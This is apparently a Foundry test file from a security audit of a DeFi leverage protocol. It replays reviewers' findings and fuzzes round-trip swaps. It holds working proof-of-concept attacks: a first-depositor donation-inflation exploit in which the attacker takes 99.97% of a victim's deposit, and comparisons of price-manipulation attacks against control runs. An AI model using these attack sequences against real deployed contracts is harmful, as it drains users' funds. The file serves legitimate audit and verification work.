// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;
import {DInflation} from "../D/DInflation.t.sol";
import {EtwapC} from "../C/EtwapC.t.sol";
import {RateC} from "../C/RateC.t.sol";
import {RoundTripA} from "../A/RoundTripA.t.sol";
import {AssetType, MintParams, TokenPrices} from "src/interfaces/ICovenant.sol";
import {BaseA} from "../A/BaseA.sol";
import {IERC20} from "@openzeppelin/token/ERC20/IERC20.sol";

/// Replays of reviewers' tests (read-only imports; the parent tests run unchanged inside these contracts).

/// B-D04: aToken first-depositor / donation inflation (re-uses D's setup; adds a B-D04-named assertion).
contract ProveP3Inflation is DInflation {
    function test_BD04_firstDepositorDonationInflation() public {
        uint256 eveStart = _setupInflation();
        _tick(1 hours);
        uint256 aliceStart = base.balanceOf(alice);
        (uint256 va, uint256 vz) = _mint(alice, 0.9e18);
        assertEq(va, 0, "victim gets 0 aTokens");
        _tick(1 hours);
        _redeem(alice, 0, vz);
        uint256 loss = aliceStart - base.balanceOf(alice);
        _redeem(eve, 0, zTok.balanceOf(eve));
        _redeem(eve, 1, 0);
        int256 pnl = int256(base.balanceOf(eve)) - int256(eveStart);
        emit log_named_uint("BD04 victim deposit", 0.9e18);
        emit log_named_uint("BD04 victim loss", loss);
        emit log_named_int("BD04 attacker pnl", pnl);
        assertGt(loss, 0.89e18);
        assertGt(pnl, 0.89e18);
        // harm in numbers (step 05b): alice (victim) loses exactly this much of her 0.9 WETH, eve gains the same
        assertEq(loss, 899706748591448859, "alice loses 0.89971 WETH of her 0.9 WETH deposit (99.97%)");
        assertEq(uint256(pnl), 899706748591448859, "eve gains exactly what alice loses");
    }
}

/// C-D02: replay C-S02 (dust holder forces a chunked exit of the last real holder).
contract ProveP3Etwap is EtwapC {}

/// C-D03 / N-notes-c.md:13: replay RateC (push-up) + the untested opposite direction; A-D04 aToken-holder variant.
contract ProveP3Rate is RateC {
    function _seed2() internal {
        _tick(12);
        _mint(alice, 100e18);
        for (uint256 i; i < 6; i++) { _tick(30 minutes); _update(); }
        _mint(eve, 10e18);
        _tick(1 hours); _update();
    }
    function _val() internal returns (uint256 v) {
        uint256 s = vm.snapshot();
        uint256 b0 = base.balanceOf(eve);
        uint256 a = aTok.balanceOf(eve); uint256 z = zTok.balanceOf(eve);
        (bool ok, , ) = _tryRedeem(eve, a, z);
        if (!ok) { _tryRedeem(eve, 0, z); _tryRedeem(eve, a, 0); }
        v = base.balanceOf(eve) - b0;
        vm.revertTo(s);
    }
    // ---- zToken-heavy / balanced eve pushes the stored price DOWN (sells zTokens for aTokens) before idle
    function _runDown(bool attack, uint256 idle) internal returns (uint256 v0, uint256 v1, uint256 notional) {
        _seed2();
        v0 = _val();
        uint256 got;
        if (attack) got = _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, zTok.balanceOf(eve) / 2, true);
        emit log_named_uint("stored sqrtP", lex.getLexState(mid).lastSqrtPriceX96);
        _tick(idle); _update();
        notional = lex.getLexState(mid).lastDebtNotionalPrice;
        if (attack) _swap(eve, AssetType.LEVERAGE, AssetType.DEBT, got, true);
        v1 = _val();
    }
    function test_CD03_pushDown_control() public {
        (uint256 v0, uint256 v1, uint256 n) = _runDown(false, 3 days);
        emit log_named_uint("down control v0", v0); emit log_named_uint("down control v1", v1); emit log_named_uint("down control notional", n);
    }
    function test_CD03_pushDown_attack() public {
        (uint256 v0, uint256 v1, uint256 n) = _runDown(true, 3 days);
        emit log_named_uint("down attack v0", v0); emit log_named_uint("down attack v1", v1); emit log_named_uint("down attack notional", n);
    }
    function test_CD03_pushDown_attackVsControl() public {
        uint256 s = vm.snapshot();
        (, uint256 c1, uint256 nc) = _runDown(false, 3 days);
        vm.revertTo(s);
        (, uint256 a1, uint256 na) = _runDown(true, 3 days);
        emit log_named_uint("control end value", c1);
        emit log_named_uint("attack end value", a1);
        emit log_named_uint("control notional", nc);
        emit log_named_uint("attack notional", na);
        emit log_named_int("attack - control (wei)", int256(a1) - int256(c1));
    }
    // ---- Isolating the rate effect from the carry of the changed position.
    // nothing world: eve does nothing. pool world: eve swaps `amt` in the pool before the idle period and swaps the
    // proceeds back after it. The fair counterfactual (same position change, rate untouched) is
    // nothing_end + carry, where carry = -amt*dPin + got*dPout uses the nothing-world mark prices (previewMint
    // TokenPrices) at the start/end of the idle period, calibrated to base wei with eve's own redeem value.
    // rate effect net of fees = pool_end - (nothing_end + carry).
    function _marks() internal view returns (uint256 pa, uint256 pz) {
        (, , , , TokenPrices memory tp) = cov.previewMint(MintParams({marketId: mid, marketParams: mp, baseAmountIn: 1e18, to: alice, minATokenAmountOut: 0, minZTokenAmountOut: 0, data: "", msgValue: 0}));
        pa = tp.aTokenPrice; pz = tp.zTokenPrice;
    }
    struct W { uint256 amt; uint256 got; uint256 v0; uint256 m0; uint256 pa0; uint256 pz0; uint256 pa1; uint256 pz1; uint256 v1; uint256 notional; }
    function _world(bool pool, bool aHeavy, bool sellA, uint256 frac, uint256 idle) internal returns (W memory w) {
        _seed2();
        if (aHeavy) { _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, zTok.balanceOf(eve), true); _tick(1 hours); _update(); }
        AssetType tin = sellA ? AssetType.LEVERAGE : AssetType.DEBT;
        AssetType tout = sellA ? AssetType.DEBT : AssetType.LEVERAGE;
        w.amt = (sellA ? aTok : zTok).balanceOf(eve) * frac / 100;
        w.v0 = _val();
        (w.pa0, w.pz0) = _marks();
        w.m0 = aTok.balanceOf(eve) * w.pa0 + zTok.balanceOf(eve) * w.pz0;
        if (pool) w.got = _swap(eve, tin, tout, w.amt, true);
        _tick(idle); _update();
        w.notional = lex.getLexState(mid).lastDebtNotionalPrice;
        (w.pa1, w.pz1) = _marks();
        if (pool) _swap(eve, tout, tin, w.got, true);
        w.v1 = _val();
    }
    function _cmp(string memory tag, bool aHeavy, bool sellA, uint256 frac, uint256 idle) internal returns (int256 d) {
        uint256 s = vm.snapshot();
        W memory n = _world(false, aHeavy, sellA, frac, idle); vm.revertTo(s);
        W memory p = _world(true, aHeavy, sellA, frac, idle); vm.revertTo(s);
        // carry of holding (-amt of tin, +got of tout) over the idle period at nothing-world marks
        int256 dPa = int256(n.pa1) - int256(n.pa0); int256 dPz = int256(n.pz1) - int256(n.pz0);
        int256 carryMark = sellA ? (-int256(p.amt) * dPa + int256(p.got) * dPz) : (-int256(p.amt) * dPz + int256(p.got) * dPa);
        int256 carry = carryMark * int256(n.v0) / int256(n.m0); // calibrate marks -> base wei
        d = int256(p.v1) - (int256(n.v1) + carry);
        emit log(tag);
        emit log_named_uint("  nothing: end value", n.v1); emit log_named_uint("  nothing: notional", n.notional);
        emit log_named_uint("  pool:    end value", p.v1); emit log_named_uint("  pool:    notional", p.notional);
        emit log_named_int("  carry of the changed position (wei)", carry);
        emit log_named_int("  pool - nothing (wei)", int256(p.v1) - int256(n.v1));
        emit log_named_int("  rate effect net of fees = pool - (nothing + carry) (wei)", d);
    }
    function test_CD03_rateEffectIsolated_balancedSellA() public { _cmp("balanced eve sells 100% a (push up), 1 day", false, true, 100, 1 days); }
    function test_CD03_rateEffectIsolated_balancedSellZ() public { _cmp("balanced eve sells 50% z (push down), 3 days", false, false, 50, 3 days); }
    function test_AD04_rateEffectIsolated_aHeavySellA() public { _cmp("a-heavy eve sells 50% a (push up), 7 days", true, true, 50, 7 days); }
    function test_AD04_rateEffectIsolated_aHeavySellA_30d() public { _cmp("a-heavy eve sells 50% a (push up), 30 days", true, true, 50, 30 days); }

    // ---- A-D04: aToken-heavy eve (leveraged) pushes the stored price UP (sells part of her aTokens) to cut the rate she pays
    function _runUpAHeavy(bool attack, uint256 idle) internal returns (uint256 v1, uint256 notional) {
        _seed2();
        // eve becomes aToken-heavy: sells all her zTokens for aTokens
        _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, zTok.balanceOf(eve), true);
        _tick(1 hours); _update();
        uint256 got;
        if (attack) got = _swap(eve, AssetType.LEVERAGE, AssetType.DEBT, aTok.balanceOf(eve) / 2, true);
        emit log_named_uint("stored sqrtP", lex.getLexState(mid).lastSqrtPriceX96);
        _tick(idle); _update();
        notional = lex.getLexState(mid).lastDebtNotionalPrice;
        if (attack) _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, got, true);
        v1 = _val();
    }
    function test_AD04_aHeavyPushUp_attackVsControl() public {
        uint256 s = vm.snapshot();
        (uint256 c1, uint256 nc) = _runUpAHeavy(false, 7 days);
        vm.revertTo(s);
        (uint256 a1, uint256 na) = _runUpAHeavy(true, 7 days);
        emit log_named_uint("AD04 control end value", c1);
        emit log_named_uint("AD04 attack end value", a1);
        emit log_named_uint("AD04 control notional", nc);
        emit log_named_uint("AD04 attack notional", na);
        emit log_named_int("AD04 attack - control (wei)", int256(a1) - int256(c1));
    }
    function test_AD04_aHeavyPushDown_attackVsControl() public {
        // same aToken-heavy eve but pushes DOWN (buys more aTokens with the rest of nothing -> uses base->leverage)
        uint256 s = vm.snapshot();
        (uint256 c1, uint256 nc) = _runUpAHeavy(false, 7 days);
        vm.revertTo(s);
        _seed2();
        _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, zTok.balanceOf(eve), true);
        _tick(1 hours); _update();
        // push down: alice-independent; eve sells 5 WETH worth of base for aTokens then sells them back after idle
        uint256 got = _swap(eve, AssetType.BASE, AssetType.LEVERAGE, 5e18, true);
        _tick(7 days); _update();
        uint256 na = lex.getLexState(mid).lastDebtNotionalPrice;
        uint256 back = _swap(eve, AssetType.LEVERAGE, AssetType.BASE, got, true);
        uint256 a1 = _val() + back;
        emit log_named_uint("AD04d control end value", c1);
        emit log_named_uint("AD04d attack end value (+5e18 spent)", a1);
        emit log_named_uint("AD04d control notional", nc);
        emit log_named_uint("AD04d attack notional", na);
        emit log_named_int("AD04d attack - control - 5e18 (wei)", int256(a1) - int256(c1) - 5e18);
    }
}

/// N-notes-a.md:17, D-D04, N-notes-d.md:15: replay A's circular-arbitrage fuzz (fee 0).
contract ProveP3RoundTrip is RoundTripA {}

/// Same round trips with the 30 bps swap fee and an 18/18-decimal, 90% LTV, 30-day market (not covered by A's run).
contract ProveP3RoundTripFee is BaseA {
    function setUp() public { _deploy(30, 9000, 1.1e18, 30 days, 18, 18, 2500e8); _mint(alice, 1000e18); _tick(2 days); _mint(alice, 500e18); _tick(2 days); }

    /// forge-config: default.fuzz.runs = 3000
    function testFuzz_fee_mintRedeem(uint256 x) public {
        x = bound(x, 1e15, 500e18);
        uint256 b0 = base.balanceOf(eve);
        (uint256 a, uint256 z) = _mint(eve, x);
        _redeem(eve, a, z);
        uint256 b1 = base.balanceOf(eve);
        assertLe(b1, b0, "mint+redeem profit");
    }

    /// forge-config: default.fuzz.runs = 3000
    function testFuzz_fee_mintSwapCycle(uint256 x, uint256 f, bool dir) public {
        x = bound(x, 1e15, 400e18);
        uint256 b0 = base.balanceOf(eve);
        (uint256 a, uint256 z) = _mint(eve, x);
        if (dir) {
            uint256 s = bound(f, z / 1e6 + 1, z);
            uint256 ga = _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, s, true);
            if (ga == 0) return;
            uint256 gz = _swap(eve, AssetType.LEVERAGE, AssetType.DEBT, ga, true);
            z = z - s + gz;
        } else {
            uint256 s = bound(f, a / 1e6 + 1, a);
            uint256 gz = _swap(eve, AssetType.LEVERAGE, AssetType.DEBT, s, true);
            if (gz == 0) return;
            uint256 ga = _swap(eve, AssetType.DEBT, AssetType.LEVERAGE, gz, true);
            a = a - s + ga;
        }
        _redeem(eve, aTok.balanceOf(eve), zTok.balanceOf(eve));
        assertLe(base.balanceOf(eve), b0, "cycle profit");
    }

    /// forge-config: default.fuzz.runs = 3000
    function testFuzz_fee_baseSwapCycle(uint256 x, bool toDebt) public {
        x = bound(x, 1e15, 400e18);
        uint256 b0 = base.balanceOf(eve);
        AssetType o = toDebt ? AssetType.DEBT : AssetType.LEVERAGE;
        uint256 got = _swap(eve, AssetType.BASE, o, x, true);
        if (got == 0) return;
        _swap(eve, o, AssetType.BASE, got, true);
        assertLe(base.balanceOf(eve), b0, "base cycle profit");
    }

    /// forge-config: default.fuzz.runs = 3000
    function testFuzz_fee_singleSidedRedeem(uint256 x, bool onlyZ) public {
        x = bound(x, 1e15, 400e18);
        uint256 b0 = base.balanceOf(eve);
        (uint256 a, uint256 z) = _mint(eve, x);
        if (onlyZ) { _redeem(eve, 0, z); _redeem(eve, a, 0); } else { _redeem(eve, a, 0); _redeem(eve, 0, z); }
        assertLe(base.balanceOf(eve), b0, "split redeem profit");
    }
}
